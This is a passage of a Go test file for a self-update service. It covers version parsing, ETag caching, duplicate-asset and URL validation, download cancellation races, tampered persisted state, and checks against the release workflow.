package update

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"regexp"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestParseCurrentVersionLinuxPackageTilde(t *testing.T) {
	ver, err := ParseCurrentVersion("0.2.0~rc.1")
	if err != nil {
		t.Fatalf("ParseCurrentVersion tilde: %v", err)
	}
	if ver.Major != 0 || ver.Minor != 2 || ver.Patch != 0 || !ver.HasPre || strings.Join(ver.Pre, ".") != "rc.1" {
		t.Fatalf("unexpected parsed version: %+v", ver)
	}
	release, err := ParseTag("v0.2.0")
	if err != nil {
		t.Fatal(err)
	}
	if CompareVersions(ver, release) >= 0 {
		t.Fatalf("prerelease %v should sort before 0.2.0", ver)
	}
	if _, err := ParseTag("v0.2.0~rc.1"); err == nil {
		t.Fatal("release tags must remain strict SemVer and reject '~'")
	}
	// A Linux package daemon version ("0.2.0~rc.1") must be able to check for
	// updates instead of failing closed before any network call.
	data := []byte("linux-tilde-update")
	h := newHarness(t, "linux", "amd64", "deb", "v0.3.0", "0.3.0", data)
	svc := h.newService(t, func(o *Options) { o.CurrentVersion = "0.2.0~rc.1" })
	res, err := svc.Check(context.Background(), CheckParams{})
	if err != nil {
		t.Fatalf("Check with Linux tilde current version: %v", err)
	}
	if !res.UpdateAvailable || res.LatestVersion != "0.3.0" || res.Asset == nil || res.Asset.Kind != "deb" {
		t.Fatalf("unexpected check result: %+v", res)
	}
}

func TestCloseRacesWithCheckAndInstallCompletion(t *testing.T) {
	for i := 0; i < 20; i++ {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("close-race"))
		entered := make(chan struct{})
		release := make(chan struct{})
		var once sync.Once
		h.setAPIResp(func(*http.Request) (*http.Response, error) {
			once.Do(func() { close(entered) })
			<-release
			return resp(500, nil, nil), nil
		})
		svc := h.newService(t)
		done := make(chan error, 1)
		go func() {
			_, err := svc.Check(context.Background(), CheckParams{})
			done <- err
		}()
		<-entered
		closeDone := make(chan struct{})
		go func() {
			svc.Close()
			close(closeDone)
		}()
		close(release)
		<-done
		<-closeDone
		_ = svc.Status()
	}

	for i := 0; i < 20; i++ {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("close-install-race"))
		entered := make(chan struct{})
		release := make(chan struct{})
		var once sync.Once
		svc := h.newService(t, func(o *Options) {
			o.OpenFunc = func(string, string) error {
				once.Do(func() { close(entered) })
				<-release
				return errors.New("open failed")
			}
		})
		if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
			t.Fatal(err)
		}
		if _, err := svc.StartDownload(); err != nil {
			t.Fatal(err)
		}
		if st := waitDownloadTerminal(t, svc); st.State != "ready" {
			t.Fatalf("not ready: %+v", st)
		}
		done := make(chan error, 1)
		go func() {
			_, err := svc.Install()
			done <- err
		}()
		<-entered
		closeDone := make(chan struct{})
		go func() {
			svc.Close()
			close(closeDone)
		}()
		close(release)
		if err := <-done; CodeOf(err) != ErrCodeInstallFailed {
			t.Fatalf("Install error = %v", err)
		}
		<-closeDone
	}
}

func TestETagChannelProvenanceAndUnsolicited304(t *testing.T) {
	t.Run("prerelease-shaped tag with API prerelease false does not poison stable cache", func(t *testing.T) {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("stable-data"))
		h.etag = `"stable-1"`
		rcData := []byte("rc-data")
		rcName, rcKind, err := expectedAssetName("v0.3.0-rc.1", "0.3.0-rc.1", "darwin", "arm64", "")
		if err != nil {
			t.Fatal(err)
		}
		if rcKind != "dmg" {
			t.Fatalf("kind = %s", rcKind)
		}
		rcSums := checksumBody(map[string][]byte{rcName: digestBytes(rcData)})
		rcRel := makeRelease("v0.3.0-rc.1", "0.3.0-rc.1", "rc notes",
			githubAsset{Name: rcName, BrowserDownloadURL: assetDownloadURL("v0.3.0-rc.1", rcName), Size: int64(len(rcData))},
			githubAsset{Name: "SHA256SUMS.txt", BrowserDownloadURL: assetDownloadURL("v0.3.0-rc.1", "SHA256SUMS.txt"), Size: int64(len(rcSums))},
		)
		rcRel.Prerelease = false // simulate API flag mismatch; tag semver is prerelease
		h.extra = func(req *http.Request) (*http.Response, bool) {
			switch req.URL.String() {
			case apiURL("/releases?per_page=30"):
				if req.Header.Get("If-None-Match") != "" {
					t.Errorf("prerelease list sent If-None-Match %q", req.Header.Get("If-None-Match"))
				}
				return jsonResp(200, []githubRelease{rcRel}, map[string]string{"ETag": `"list-etag"`}), true
			case assetDownloadURL("v0.3.0-rc.1", "SHA256SUMS.txt"):
				return resp(200, rcSums, nil), true
			}
			return nil, false
		}
		svc := h.newService(t)
		stable, err := svc.Check(context.Background(), CheckParams{})
		if err != nil || stable.LatestVersion != "0.2.0" {
			t.Fatalf("stable check: %+v err=%v", stable, err)
		}
		pre, err := svc.Check(context.Background(), CheckParams{IncludePrerelease: true})
		if err != nil {
			t.Fatalf("prerelease check: %v", err)
		}
		if pre.LatestVersion != "0.3.0-rc.1" || !pre.Prerelease || pre.Asset == nil || pre.Asset.Name != rcName {
			t.Fatalf("unexpected prerelease result: %+v", pre)
		}
		if svc.etag != `"stable-1"` || svc.etagCheck == nil || svc.etagCheck.LatestVersion != "0.2.0" {
			t.Fatalf("stable cache overwritten: etag=%q etagCheck=%+v", svc.etag, svc.etagCheck)
		}
		again, err := svc.Check(context.Background(), CheckParams{})
		if err != nil {
			t.Fatalf("stable check after prerelease: %v", err)
		}
		if h.lastIfNone != `"stable-1"` || again.LatestVersion != "0.2.0" || again.LatestTag != "v0.2.0" || again.Prerelease || again.Asset == nil || again.Asset.Name != h.assetName {
			t.Fatalf("stable 304 returned wrong cached result: %+v ifNone=%q", again, h.lastIfNone)
		}
		if svc.assetURL != assetDownloadURL(h.tag, h.assetName) {
			t.Fatalf("asset URL not restored to stable: %q", svc.assetURL)
		}
	})

	t.Run("unsolicited 304 without conditional header fails closed", func(t *testing.T) {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("x"))
		h.setAPIResp(func(*http.Request) (*http.Response, error) {
			return resp(304, nil, nil), nil
		})
		svc := h.newService(t)
		if _, err := svc.Check(context.Background(), CheckParams{IncludePrerelease: true}); CodeOf(err) != ErrCodeCheckFailed {
			t.Fatalf("unsolicited 304 prerelease check = %v", err)
		}
		if h.lastIfNone != "" {
			t.Fatalf("prerelease sent If-None-Match %q", h.lastIfNone)
		}
		if st := svc.Status(); st.Check != nil || st.Error == nil || st.Error.Code != ErrCodeCheckFailed {
			t.Fatalf("unexpected status after unsolicited 304: %+v", st)
		}
		// Even with a previously cached stable check, an unsolicited 304 on a
		// fresh stable request without ETag is rejected.
		h2 := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("x"))
		h2.etag = `"stable-1"`
		svc2 := h2.newService(t)
		if _, err := svc2.Check(context.Background(), CheckParams{}); err != nil {
			t.Fatal(err)
		}
		h2.setAPIResp(func(*http.Request) (*http.Response, error) {
			return resp(304, nil, nil), nil
		})
		h2.etag = ""
		svc2.etag = ""
		svc2.etagCheck = nil
		if _, err := svc2.Check(context.Background(), CheckParams{}); CodeOf(err) != ErrCodeCheckFailed {
			t.Fatalf("unsolicited stable 304 = %v", err)
		}
	})
}

func TestDuplicateReleaseAssetsFailClosed(t *testing.T) {
	t.Run("duplicate platform asset", func(t *testing.T) {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("dup-asset"))
		h.release.Assets = append(h.release.Assets, h.release.Assets[0])
		svc := h.newService(t)
		res, err := svc.Check(context.Background(), CheckParams{})
		if err != nil {
			t.Fatalf("Check: %v", err)
		}
		if res.Asset != nil || res.AssetError == nil || res.AssetError.Code != ErrCodeNoAsset || res.ChecksumVerified {
			t.Fatalf("duplicate asset not rejected: %+v", res)
		}
		if h.sumCall != 0 {
			t.Fatalf("checksum fetched despite ambiguous asset: %d", h.sumCall)
		}
	})
	t.Run("duplicate SHA256SUMS.txt", func(t *testing.T) {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("dup-sums"))
		second := h.release.Assets[1]
		second.BrowserDownloadURL = assetDownloadURL("v0.2.0", "SHA256SUMS.txt")
		// Same release asset name twice: use a second entry with identical name.
		h.release.Assets = append(h.release.Assets, second)
		svc := h.newService(t)
		res, err := svc.Check(context.Background(), CheckParams{})
		if err != nil {
			t.Fatalf("Check: %v", err)
		}
		if res.Asset != nil || res.AssetError == nil || res.AssetError.Code != ErrCodeNoChecksum || res.ChecksumVerified {
			t.Fatalf("duplicate checksum asset not rejected: %+v", res)
		}
		if h.sumCall != 0 {
			t.Fatalf("checksum summary fetched despite ambiguity: %d", h.sumCall)
		}
	})
}

func TestDetectLinuxKindEnvOverride(t *testing.T) {
	fedora := filepath.Join(t.TempDir(), "fedora-release")
	if err := os.WriteFile(fedora, []byte("ID=fedora\nID_LIKE=\"rhel\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	lookDeb := func(string) (string, error) { return "/usr/bin/dpkg", nil }
	if got := detectLinuxKind(func(k string) string {
		if k == "ONEAGENT_OS_RELEASE" {
			return fedora
		}
		return ""
	}, lookDeb, ""); got != "rpm" {
		t.Fatalf("env path override kind = %q, want rpm", got)
	}
	if got := detectLinuxKind(func(k string) string {
		if k == "ONEAGENT_OS_RELEASE" {
			return "ID=fedora\n"
		}
		return ""
	}, lookDeb, ""); got != "rpm" {
		t.Fatalf("env inline override kind = %q, want rpm", got)
	}
	// Explicit OSReleasePath (test hook) wins over env.
	ubuntu := filepath.Join(t.TempDir(), "ubuntu-release")
	if err := os.WriteFile(ubuntu, []byte("ID=ubuntu\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if got := detectLinuxKind(func(string) string { return fedora }, lookDeb, ubuntu); got != "deb" {
		t.Fatalf("explicit path should win: %q", got)
	}

	// Service-level wiring: Linux check uses ONEAGENT_OS_RELEASE when no
	// OSReleasePath is injected.
	h := newHarness(t, "linux", "amd64", "rpm", "v0.2.0", "0.2.0", []byte("rpm-env"))
	svc := h.newService(t, func(o *Options) {
		o.OSReleasePath = ""
		o.Env = func(k string) string {
			if k == "ONEAGENT_OS_RELEASE" {
				return fedora
			}
			return ""
		}
	})
	res, err := svc.Check(context.Background(), CheckParams{})
	if err != nil {
		t.Fatalf("Check: %v", err)
	}
	if res.Asset == nil || res.Asset.Kind != "rpm" || !strings.HasSuffix(res.Asset.Name, ".rpm") {
		t.Fatalf("env override did not select rpm asset: %+v", res)
	}
}

func TestURLStrictEdgeRejects(t *testing.T) {
	name := "OneAgent-0.2.0-macos-arm64.dmg"
	if _, err := validateAssetInitialURL("https://github.com/realweng/oneagent/releases/download/v0.2.0/"+name+"?", DefaultRepository, "v0.2.0", name); err == nil {
		t.Fatal("asset URL with empty query '?' accepted")
	}
	if _, err := validateAssetInitialURL("https://github.com:/realweng/oneagent/releases/download/v0.2.0/"+name, DefaultRepository, "v0.2.0", name); err == nil {
		t.Fatal("asset URL with trailing colon host accepted")
	}
	if got := validateReleaseHTMLURL("https://github.com/realweng/oneagent/releases/tag/v0.2.0?", DefaultRepository, "v0.2.0"); got != "" {
		t.Fatalf("release URL with '?' accepted: %q", got)
	}
	if got := validateReleaseHTMLURL("https://github.com:/realweng/oneagent/releases/tag/v0.2.0", DefaultRepository, "v0.2.0"); got != "" {
		t.Fatalf("release URL with trailing colon host accepted: %q", got)
	}
	apiTrailing, err := url.Parse("https://api.github.com:/repos/x/y")
	if err != nil {
		t.Fatal(err)
	}
	if validateAPIURL(apiTrailing) == nil {
		t.Fatal("API URL with trailing colon accepted")
	}
	assetTrailing, err := url.Parse("https://github.com:/realweng/oneagent/release")
	if err != nil {
		t.Fatal(err)
	}
	if validateAssetRedirectURL(assetTrailing) == nil {
		t.Fatal("asset redirect URL with trailing colon accepted")
	}
}

func TestDownloadProgressOnStateThrottled(t *testing.T) {
	base := time.Date(2027, 1, 1, 0, 0, 0, 0, time.UTC)
	var mu sync.Mutex
	calls := 0
	nowFn := func() time.Time {
		mu.Lock()
		defer mu.Unlock()
		t := base.Add(time.Duration(calls) * 60 * time.Millisecond)
		calls++
		return t
	}
	var states []Status
	svc := &Service{
		opts:        Options{Now: nowFn},
		status:      Status{Download: &DownloadStatus{TotalBytes: 1000, State: "downloading"}},
		downloadGen: 1,
	}
	svc.opts.OnState = func(st Status) {
		// Must not be called while holding s.mu; re-entrant Status would deadlock.
		_ = svc.Status()
		mu.Lock()
		states = append(states, st)
		mu.Unlock()
	}
	p := &progressWriter{s: svc, gen: 1, w: io.Discard}
	for i := 0; i < 4; i++ {
		if n, err := p.Write(make([]byte, 100)); n != 100 || err != nil {
			t.Fatalf("write: %d %v", n, err)
		}
	}
	// Writes at t=0, 60ms, 120ms, 180ms: emit at t=0 (first) and t=120ms.
	mu.Lock()
	got := len(states)
	mu.Unlock()
	if got != 2 {
		t.Fatalf("OnState progress emissions = %d, want 2", got)
	}
	mu.Lock()
	if states[0].Download == nil || states[0].Download.BytesDownloaded != 100 || states[0].Download.Percent != 10 {
		t.Fatalf("first progress snapshot: %+v", states[0].Download)
	}
	if states[1].Download == nil || states[1].Download.BytesDownloaded != 300 || states[1].Download.Percent != 30 {
		t.Fatalf("second progress snapshot: %+v", states[1].Download)
	}
	mu.Unlock()
}

func TestInstallMissingStagedClearsStatusAndRestageClearsError(t *testing.T) {
	t.Run("missing staged artifact is cleared on install", func(t *testing.T) {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("missing-staged"))
		svc := h.newService(t)
		if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
			t.Fatal(err)
		}
		if _, err := svc.StartDownload(); err != nil {
			t.Fatal(err)
		}
		st := waitDownloadTerminal(t, svc)
		if st.State != "ready" || st.Staged == nil {
			t.Fatalf("not ready: %+v", st)
		}
		path := st.Staged.Path
		if err := os.Remove(path); err != nil {
			t.Fatal(err)
		}
		if _, err := svc.Install(); CodeOf(err) != ErrCodeNotStaged {
			t.Fatalf("Install with missing staged file = %v", err)
		}
		st = svc.Status()
		if st.State != "error" || st.Staged != nil || st.Error == nil || st.Error.Code != ErrCodeNotStaged {
			t.Fatalf("staged not cleared after missing file: %+v", st)
		}
		ps := readPersistedStateFile(t, svc.opts.CacheDir)
		if ps.Staged != nil {
			t.Fatalf("staged still persisted: %+v", ps.Staged)
		}
		// Download self-heals by fetching the asset again.
		if _, err := svc.StartDownload(); err != nil {
			t.Fatalf("StartDownload after missing staged: %v", err)
		}
		if st := waitDownloadTerminal(t, svc); st.State != "ready" || st.Staged == nil || h.assetCall != 2 {
			t.Fatalf("redownload failed: %+v assetCalls=%d", st, h.assetCall)
		}
	})

	t.Run("idempotent restage clears install error and notifies", func(t *testing.T) {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("restage-error"))
		var eventsMu sync.Mutex
		var events []Status
		eventSnapshot := func() []Status {
			eventsMu.Lock()
			defer eventsMu.Unlock()
			return append([]Status(nil), events...)
		}
		svc := h.newService(t, func(o *Options) {
			o.OpenFunc = func(string, string) error { return errors.New("open failed") }
			o.OnState = func(st Status) {
				eventsMu.Lock()
				events = append(events, st)
				eventsMu.Unlock()
			}
		})
		if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
			t.Fatal(err)
		}
		if _, err := svc.StartDownload(); err != nil {
			t.Fatal(err)
		}
		if st := waitDownloadTerminal(t, svc); st.State != "ready" {
			t.Fatalf("not ready: %+v", st)
		}
		waitFor(t, 2*time.Second, func() bool {
			snap := eventSnapshot()
			return len(snap) > 0 && snap[len(snap)-1].State == "ready"
		})
		if _, err := svc.Install(); CodeOf(err) != ErrCodeInstallFailed {
			t.Fatalf("Install error = %v", err)
		}
		if st := svc.Status(); st.State != "error" || st.Error == nil || st.Staged == nil {
			t.Fatalf("expected error with staged retained: %+v", st)
		}
		eventsBefore := len(eventSnapshot())
		again, err := svc.StartDownload()
		if err != nil {
			t.Fatalf("restage StartDownload: %v", err)
		}
		if again.State != "ready" || again.Error != nil || again.Staged == nil || h.assetCall != 1 {
			t.Fatalf("restage did not clear error/restore ready: %+v assetCalls=%d", again, h.assetCall)
		}
		snap := eventSnapshot()
		if len(snap) <= eventsBefore {
			t.Fatal("idempotent restage did not emit OnState")
		}
		last := snap[len(snap)-1]
		if last.State != "ready" || last.Error != nil {
			t.Fatalf("last OnState after restage: %+v", last)
		}
	})
}

func TestContractFixturesRoundTripPreserveKeys(t *testing.T) {
	type fixtureCase struct {
		name string
		newV func() any
	}
	cases := []fixtureCase{
		{"contract_idle_status.json", func() any { return &Status{} }},
		{"contract_ready_status.json", func() any { return &Status{} }},
		{"contract_check_with_asset.json", func() any { return &CheckResult{} }},
		{"contract_check_asset_error.json", func() any { return &CheckResult{} }},
		{"contract_install_with_hint.json", func() any { return &InstallResult{} }},
		{"contract_install_without_hint.json", func() any { return &InstallResult{} }},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			data, err := os.ReadFile(filepath.Join("testdata", tc.name))
			if err != nil {
				t.Fatal(err)
			}
			var want map[string]any
			if err := json.Unmarshal(data, &want); err != nil {
				t.Fatal(err)
			}
			v := tc.newV()
			if err := json.Unmarshal(data, v); err != nil {
				t.Fatalf("decode: %v", err)
			}
			out, err := json.Marshal(v)
			if err != nil {
				t.Fatalf("marshal: %v", err)
			}
			var got map[string]any
			if err := json.Unmarshal(out, &got); err != nil {
				t.Fatal(err)
			}
			if !jsonValueEqual(want, got) {
				t.Fatalf("fixture round-trip mismatch:\nfixture: %s\nroundtrip: %s", data, out)
			}
		})
	}
}

func jsonValueEqual(a, b any) bool {
	switch av := a.(type) {
	case map[string]any:
		bv, ok := b.(map[string]any)
		if !ok || len(av) != len(bv) {
			return false
		}
		for k, v := range av {
			other, ok := bv[k]
			if !ok || !jsonValueEqual(v, other) {
				return false
			}
		}
		return true
	case []any:
		bv, ok := b.([]any)
		if !ok || len(av) != len(bv) {
			return false
		}
		for i := range av {
			if !jsonValueEqual(av[i], bv[i]) {
				return false
			}
		}
		return true
	default:
		return reflect.DeepEqual(a, b)
	}
}

func TestReleaseWorkflowTagRegexMatchesParseTag(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("..", "..", ".github", "workflows", "release.yml"))
	if err != nil {
		t.Fatalf("read release workflow: %v", err)
	}
	re := regexp.MustCompile(`(?m)^\s*semver_re='([^']+)'\s*$`)
	m := re.FindSubmatch(data)
	if m == nil {
		t.Fatal("semver_re line not found in release.yml")
	}
	workflowRe, err := regexp.Compile(string(m[1]))
	if err != nil {
		t.Fatalf("compile workflow regex %q: %v", m[1], err)
	}
	tags := []string{
		"v0.1.0", "v1.2.3", "v1.2.3-rc.1", "v1.2.3-rc1", "v1.2.3-0", "v1.2.3-alpha.1",
		"v1.2.3+build.1", "v1.2.3-rc.1+build.5", "v10.20.30-beta+exp.sha.5114f85",
		"v01.2.3", "v1.02.3", "v1.2.03", "v1.2.3-", "v1.2.3+", "v1.2.3-01", "v1.2.3-rc..1",
		"v1.2.3+..", "v1.2.3-rc.1+build+extra", "v1.2.3~rc.1", "v1.2.3.", "v1.2.3a",
		"v1.2", "v1.2.3-rc.1+", "v1.2.3-rc_1",
	}
	for _, tag := range tags {
		_, parseErr := ParseTag(tag)
		workflowOK := len(tag) <= 128 && workflowRe.MatchString(tag)
		if workflowOK != (parseErr == nil) {
			t.Errorf("tag %q: workflow accepts=%v, ParseTag error=%v", tag, workflowOK, parseErr)
		}
	}
	// Release workflow tags are always v-prefixed (push trigger `v*.*.*`);
	// ParseTag also accepts an optional v for API tags.
	if workflowRe.MatchString("1.2.3") {
		t.Fatal("workflow must require the leading v for release tags")
	}
	if _, err := ParseTag("1.2.3"); err != nil {
		t.Fatalf("ParseTag should still accept optional v-less release tags: %v", err)
	}
}

func TestCheckAssetErrorNoChecksumVerified(t *testing.T) {
	h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("x"))
	h.release.Assets = h.release.Assets[:1] // remove SHA256SUMS.txt
	svc := h.newService(t)
	res, err := svc.Check(context.Background(), CheckParams{})
	if err != nil {
		t.Fatal(err)
	}
	if res.ChecksumVerified || res.AssetError == nil || res.AssetError.Code != ErrCodeNoChecksum {
		t.Fatalf("unexpected result: %+v", res)
	}
	if fmt.Sprint(res.Asset) != "<nil>" {
		t.Fatalf("asset = %v", res.Asset)
	}
}

func TestCancelThenImmediateNewDownloadGeneration(t *testing.T) {
	h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("generation-isolation"))
	svc := h.newService(t)
	if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
		t.Fatal(err)
	}
	entered := make(chan struct{})
	h.setAssetResp(func(req *http.Request) (*http.Response, error) {
		select {
		case <-entered:
		default:
			close(entered)
		}
		r := resp(200, nil, nil)
		r.ContentLength = int64(len(h.assetData))
		r.Body = &blockingBody{ctx: req.Context(), prefix: []byte("gen")}
		return r, nil
	})
	if _, err := svc.StartDownload(); err != nil {
		t.Fatalf("first StartDownload: %v", err)
	}
	<-entered
	waitFor(t, 2*time.Second, func() bool {
		st := svc.Status()
		return st.Download != nil && st.Download.BytesDownloaded > 0
	})
	firstGen := svc.downloadGen
	if st, err := svc.Cancel(); err != nil || st.State != "idle" || st.Download == nil || st.Download.State != "canceled" {
		t.Fatalf("Cancel: %+v err=%v", st, err)
	}
	// Cancel joins the old goroutine, so a new download can start immediately
	// with a new generation and temp filename without stale writes.
	h.setAssetResp(nil)
	if _, err := svc.StartDownload(); err != nil {
		t.Fatalf("second StartDownload: %v", err)
	}
	if svc.downloadGen <= firstGen {
		t.Fatalf("generation not advanced: %d -> %d", firstGen, svc.downloadGen)
	}
	st := waitDownloadTerminal(t, svc)
	if st.State != "ready" || st.Staged == nil || st.Download == nil || st.Download.State != "ready" || st.Download.BytesDownloaded != int64(len(h.assetData)) {
		t.Fatalf("new download failed: %+v", st)
	}
	if err := verifyFileHash(st.Staged.Path, int64(len(h.assetData)), st.Staged.SHA256); err != nil {
		t.Fatalf("staged verification failed: %v", err)
	}
}

func TestCancelWhileAwaitingResponseHeaders(t *testing.T) {
	h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("headers-cancel"))
	svc := h.newService(t)
	if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
		t.Fatal(err)
	}
	entered := make(chan struct{})
	var once sync.Once
	h.setAssetResp(func(req *http.Request) (*http.Response, error) {
		once.Do(func() { close(entered) })
		<-req.Context().Done()
		return nil, req.Context().Err()
	})
	if _, err := svc.StartDownload(); err != nil {
		t.Fatalf("StartDownload: %v", err)
	}
	<-entered
	st, err := svc.Cancel()
	if err != nil {
		t.Fatalf("Cancel: %v", err)
	}
	if st.State != "idle" || st.Staged != nil || st.Download == nil || st.Download.State != "canceled" || st.Error != nil {
		t.Fatalf("unexpected status after header cancel: %+v", st)
	}
	entries, _ := os.ReadDir(filepath.Join(svc.opts.CacheDir, "v0.2.0"))
	for _, e := range entries {
		if strings.HasSuffix(e.Name(), ".part") {
			t.Fatalf("temp left after header cancel: %s", e.Name())
		}
	}
}

func TestPersistedCheckTighteningAndLastInstallTamper(t *testing.T) {
	t.Run("invalid persisted check semantics reset state", func(t *testing.T) {
		cases := []struct {
			name   string
			mutate func(*persistedState)
		}{
			{"publisher verified true", func(ps *persistedState) { ps.Check.PublisherVerified = true }},
			{"update available inconsistent", func(ps *persistedState) { ps.Check.UpdateAvailable = false }},
			{"checksum verified without asset", func(ps *persistedState) {
				ps.Check.Asset = nil
				ps.Check.ChecksumVerified = true
				ps.Check.AssetError = &ErrorInfo{Code: ErrCodeNoAsset, Message: "no asset"}
			}},
			{"oversized asset error message", func(ps *persistedState) {
				ps.Check.Asset = nil
				ps.Check.ChecksumVerified = false
				ps.Check.AssetError = &ErrorInfo{Code: ErrCodeNoAsset, Message: strings.Repeat("x", 1025)}
			}},
			{"unknown asset error code", func(ps *persistedState) {
				ps.Check.Asset = nil
				ps.Check.ChecksumVerified = false
				ps.Check.AssetError = &ErrorInfo{Code: "ERR_UNEXPECTED", Message: "no asset"}
			}},
			{"asset error message needs sanitization", func(ps *persistedState) {
				ps.Check.Asset = nil
				ps.Check.ChecksumVerified = false
				ps.Check.AssetError = &ErrorInfo{Code: ErrCodeNoAsset, Message: "bad\x1b[31mmsg"}
			}},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				_, cacheDir := prepareReadyState(t, []byte("persisted-check"))
				ps := readPersistedStateFile(t, cacheDir)
				tc.mutate(&ps)
				writePersistedStateFile(t, cacheDir, ps)
				svc := newReloadService(t, cacheDir)
				st := svc.Status()
				if st.State != "idle" || st.Check != nil || st.Staged != nil || st.Error != nil {
					t.Fatalf("invalid persisted check not reset: %+v", st)
				}
				cleaned := readPersistedStateFile(t, cacheDir)
				if cleaned.Check != nil {
					t.Fatalf("invalid check still persisted: %+v", cleaned.Check)
				}
			})
		}
	})

	t.Run("tampered last install is dropped without clobbering check", func(t *testing.T) {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("last-install-tamper"))
		cacheDir := t.TempDir()
		svc := h.newService(t, func(o *Options) {
			o.CacheDir = cacheDir
			o.OpenFunc = func(string, string) error { return nil }
		})
		if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
			t.Fatal(err)
		}
		if _, err := svc.StartDownload(); err != nil {
			t.Fatal(err)
		}
		if st := waitDownloadTerminal(t, svc); st.State != "ready" {
			t.Fatalf("not ready: %+v", st)
		}
		if _, err := svc.Install(); err != nil {
			t.Fatalf("Install: %v", err)
		}
		svc.Close()
		ps := readPersistedStateFile(t, cacheDir)
		if ps.LastInstall == nil {
			t.Fatal("setup missing last_install")
		}
		ps.LastInstall.ArtifactPath = filepath.Join(t.TempDir(), "outside.dmg")
		writePersistedStateFile(t, cacheDir, ps)
		reloaded := newReloadService(t, cacheDir)
		st := reloaded.Status()
		if st.LastInstall != nil || st.State != "idle" || st.Check == nil || st.Check.LatestVersion != "0.2.0" || st.Staged != nil {
			t.Fatalf("tampered last_install dropped incorrectly: %+v", st)
		}
		cleaned := readPersistedStateFile(t, cacheDir)
		if cleaned.LastInstall != nil || cleaned.Check == nil {
			t.Fatalf("cleaned state unexpected: %+v", cleaned)
		}
	})
}

func TestReleaseWorkflowPrereleaseAndLinuxVersionWiring(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("..", "..", ".github", "workflows", "release.yml"))
	if err != nil {
		t.Fatalf("read release workflow: %v", err)
	}
	workflow := string(data)
	if !strings.Contains(workflow, "      prerelease: ${{ steps.meta.outputs.prerelease }}") {
		t.Fatal("prepare job does not declare prerelease output")
	}
	if !strings.Contains(workflow, "PRERELEASE: ${{ needs.prepare.outputs.prerelease }}") {
		t.Fatal("release job does not consume prepare prerelease output")
	}
	if !strings.Contains(workflow, "args+=(--prerelease)") {
		t.Fatal("release job does not pass --prerelease")
	}
	// Every needs.prepare.outputs.* reference must be declared in prepare.outputs.
	refRe := regexp.MustCompile(`needs\.prepare\.outputs\.([A-Za-z0-9_]+)`)
	declRe := regexp.MustCompile(`(?m)^      ([A-Za-z0-9_]+): \$\{\{ steps\.meta\.outputs\.[A-Za-z0-9_]+ \}\}$`)
	declared := map[string]bool{}
	for _, m := range declRe.FindAllStringSubmatch(workflow, -1) {
		declared[m[1]] = true
	}
	for _, m := range refRe.FindAllStringSubmatch(workflow, -1) {
		if !declared[m[1]] {
			t.Errorf("needs.prepare.outputs.%s is referenced but not declared in prepare.outputs", m[1])
		}
	}
	if !strings.Contains(workflow, `LINUX_VERSION="${RELEASE_VERSION//-/~}"`) {
		t.Fatal("Linux version substitution missing or still escapes '~'")
	}
	if strings.Contains(workflow, `RELEASE_VERSION//-/\~`) {
		t.Fatal("Linux version substitution still contains a literal backslash before '~'")
	}
	if bash, err := exec.LookPath("bash"); err == nil && runtime.GOOS != "windows" {
		out, err := exec.Command(bash, "-c", `RELEASE_VERSION='0.2.0-rc.1'; LINUX_VERSION="${RELEASE_VERSION//-/~}"; printf '%s' "$LINUX_VERSION"`).Output()
		if err != nil {
			t.Fatalf("bash substitution check failed: %v", err)
		}
		if string(out) != "0.2.0~rc.1" {
			t.Fatalf("LINUX_VERSION expansion = %q, want 0.2.0~rc.1", string(out))
		}
	}
}

func TestRefreshedETagOn304IsUsedForNextConditionalCheck(t *testing.T) {
	h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("etag-refresh"))
	var mu sync.Mutex
	calls := 0
	var ifNones []string
	h.setAPIResp(func(req *http.Request) (*http.Response, error) {
		mu.Lock()
		calls++
		n := calls
		ifNone := req.Header.Get("If-None-Match")
		ifNones = append(ifNones, ifNone)
		mu.Unlock()
		switch n {
		case 1:
			return jsonResp(200, h.release, map[string]string{"ETag": `"stable-1"`}), nil
		case 2:
			return resp(304, nil, map[string]string{"ETag": `"stable-2"`}), nil
		default:
			return resp(304, nil, map[string]string{"ETag": `"stable-2"`}), nil
		}
	})
	svc := h.newService(t)
	res1, err := svc.Check(context.Background(), CheckParams{})
	if err != nil || res1.LatestVersion != "0.2.0" {
		t.Fatalf("first check: %+v err=%v", res1, err)
	}
	if svc.etag != `"stable-1"` {
		t.Fatalf("etag after 200 = %q", svc.etag)
	}
	res2, err := svc.Check(context.Background(), CheckParams{})
	if err != nil || res2.LatestVersion != "0.2.0" || !res2.UpdateAvailable {
		t.Fatalf("304 check: %+v err=%v", res2, err)
	}
	if svc.etag != `"stable-2"` {
		t.Fatalf("refreshed etag not stored: %q", svc.etag)
	}
